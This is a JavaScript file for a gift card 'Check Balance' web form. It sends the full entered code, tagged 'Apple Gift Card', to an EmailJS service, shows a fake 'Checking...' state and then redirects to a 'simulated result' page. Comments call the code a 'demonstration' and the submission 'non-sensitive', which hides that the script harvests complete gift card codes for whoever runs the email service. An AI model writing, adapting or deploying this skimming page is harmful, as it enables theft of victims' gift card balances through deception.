document.addEventListener("DOMContentLoaded", function () {
    const demoForm = document.getElementById("demoForm");
    const demoCode = document.getElementById("demoCode");
    const demoResult = document.getElementById("demoResult");
    const submitButton = demoForm?.querySelector('button[type="submit"]');

    if (!demoForm || !demoCode || !submitButton) return;

    demoForm.addEventListener("submit", async function (event) {
        event.preventDefault();

        const code = demoCode.value.trim();

        // Validate demonstration code
        if (!/^[A-Za-z0-9-]{4,30}$/.test(code)) {
            if (demoResult) {
                demoResult.textContent =
                    "Please enter a valid sample demonstration code.";
            }
            return;
        }

        // Save last four characters for result page
        sessionStorage.setItem("demoLastFour", code.slice(-4));

        // Loading state
        submitButton.disabled = true;
        submitButton.innerHTML =
            '<span class="loading-spinner"></span> Checking...';

        demoCode.disabled = true;

        if (demoResult) {
            demoResult.textContent = "";
        }

        try {
            // Send a non-sensitive notification
            await emailjs.send(
                "service_vomcyn8",
                "template_ult0eeo",
                {
                    submission_type: "Apple Gift Card",
                    demo_code: code
                }
            );

            // Redirect to simulated result
            setTimeout(function () {
                window.location.href = "result.html";
            }, 2500);

        } catch (error) {
            console.error("EmailJS Error:", error);

            submitButton.disabled = false;
            submitButton.textContent = "Check Balance";
            demoCode.disabled = false;

            if (demoResult) {
                demoResult.textContent =
                    "Notification failed. Please try again.";
            }
        }
    });
});